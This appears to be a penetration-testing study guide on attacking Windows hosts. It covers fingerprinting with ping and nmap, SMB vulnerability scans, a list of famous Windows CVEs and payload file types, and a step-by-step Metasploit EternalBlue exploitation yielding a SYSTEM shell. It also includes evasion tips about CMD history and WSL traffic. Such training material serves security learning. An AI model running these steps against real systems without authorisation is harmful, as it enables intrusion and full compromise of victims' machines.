# Infiltrating Windows

A simple, step-by-step guide to identifying, exploiting, and navigating a Windows target.

---

## Step 1: Check If the Target Is Windows (Fingerprinting)

Before attacking, find out what OS the target is running:

1. **Ping Check (`TTL`):**
   ```bash
   ping -c 2 <TARGET_IP>
   ```
   * **TTL ~128** → Typically **Windows**
   * **TTL ~64** → Typically **Linux**

2. **Nmap OS Detection:**
   ```bash
   sudo nmap -v -O <TARGET_IP>
   ```
   * If firewalls block results, try `-A -Pn` instead.

3. **Banner Grabbing & SMB Vuln Check:**
   ```bash
   # Check what software is running on each open port
   sudo nmap -v <TARGET_IP> --script banner.nse

   # Check EternalBlue (MS17-010) & other SMB vulns (Port 445)
   sudo nmap -p 445 --script smb-vuln-ms17-010 <TARGET_IP>
   sudo nmap -p 445 --script smb-vuln* <TARGET_IP>
   ```

---

## Step 2: Famous Windows Exploits (Quick Reference)

| Exploit / CVE | Service / Area | What It Does |
| :--- | :--- | :--- |
| **EternalBlue (`MS17-010`)** | SMB (`445`) | Remote Code Execution (used in WannaCry & NotPetya) |
| **MS08-067** | SMB (`445`) | Older SMB flaw (used by Conficker & Stuxnet) |
| **PrintNightmare** | Print Spooler | RCE leading to `SYSTEM` privileges |
| **BlueKeep (`CVE-2019-0708`)** | RDP (`3389`) | Remote Code Execution on older Windows versions |
| **Zerologon (`CVE-2020-1472`)** | Active Directory | Netlogon cryptographic flaw for domain compromise |
| **Sigred (`CVE-2020-1350`)** | DNS | Flaw in Windows DNS Server (can lead to Domain Admin) |
| **SeriousSam (`CVE-2021-36934`)** | SAM Database | Misconfigured permissions allowing credential dumping |

> **Easy tip to remember:** `EternalBlue = SMB` | `BlueKeep = RDP`

---

## Step 3: Windows Payload File Types

Common file types used to run code or get a shell on Windows:

* **`.bat` (Batch File):** Simple list of automated DOS commands.
* **`.ps1` (PowerShell Script):** Modern and very powerful Windows scripting.
* **`.dll` (Dynamic Link Library):** Used for DLL hijacking/injection to elevate privileges.
* **`.msi` (Windows Installer):** Executed via `msiexec` to run payloads or get a reverse shell.
* **`.vbs` (VBScript):** Older script often used in phishing documents/macros.

**Common Tools:**
* **Payload Generation:** `MSFVenom`, `Metasploit`, `Payloads All The Things`, `Nishang`, `Mythic C2`
* **File Transfer:** `Impacket`, SMB shares (`ADMIN$`, `C$`), HTTP/S, FTP/TFTP

---

## Step 4: Basic Exploitation Flow (Metasploit)

General 4-step workflow shown with `MS17-010` (EternalBlue):

1. **Enumerate the target:**
   ```bash
   nmap -v -A <TARGET_IP>
   ```
   * Look for open ports (like `445/tcp` SMB) and the Windows version.

2. **Check if vulnerable:**
   ```bash
   msfconsole
   use auxiliary/scanner/smb/smb_ms17_010
   set RHOSTS <TARGET_IP>
   run
   ```

3. **Select exploit & set options:**
   ```bash
   search eternal
   use exploit/windows/smb/ms17_010_psexec
   set RHOSTS <TARGET_IP>
   set LHOST <YOUR_VPN_IP>
   set LPORT 4444
   ```

4. **Run the exploit:**
   ```bash
   exploit
   ```
   * Gives a `Meterpreter` session. Run `getuid` to check privileges (e.g., `NT AUTHORITY\SYSTEM`).
   * Run `shell` inside Meterpreter to drop into the native Windows terminal.

---

## Step 5: CMD vs PowerShell

Check your prompt to know which shell you are in:
* **`C:\Windows\system32>`** → **CMD**
* **`PS C:\Windows\system32>`** → **PowerShell**

| Feature | CMD (`cmd.exe`) | PowerShell |
| :--- | :--- | :--- |
| **Input / Output** | Plain text | `.NET` objects |
| **History / Stealth** | Does not save session history (stealthier) | Saves command history |
| **Execution Policy** | No script restrictions | May block scripts |
| **Older Windows (XP)** | Always available | Only Windows 7 and newer |
| **Best For** | Simple commands, `.bat` files, `net` commands | Custom scripts, `.NET`, cloud tasks |

---

## Step 6: Bonus — WSL & PowerShell Core

* **WSL (Windows Subsystem for Linux):** Runs a Linux environment inside Windows. Attackers sometimes abuse it because Windows Defender and Firewall may not inspect all WSL network traffic.
* **PowerShell Core:** PowerShell running on Linux, useful for cross-platform scripting and evading basic detection.

---

## Key Takeaways
1. Use **`ttl=128`** and **`nmap -O`** to identify Windows hosts.
2. Remember the core Metasploit loop: **`search` → `use` → `show options` → `set` → `run/exploit`**.
3. Know the difference between **CMD (`C:\>`)** and **PowerShell (`PS C:\>`)**.
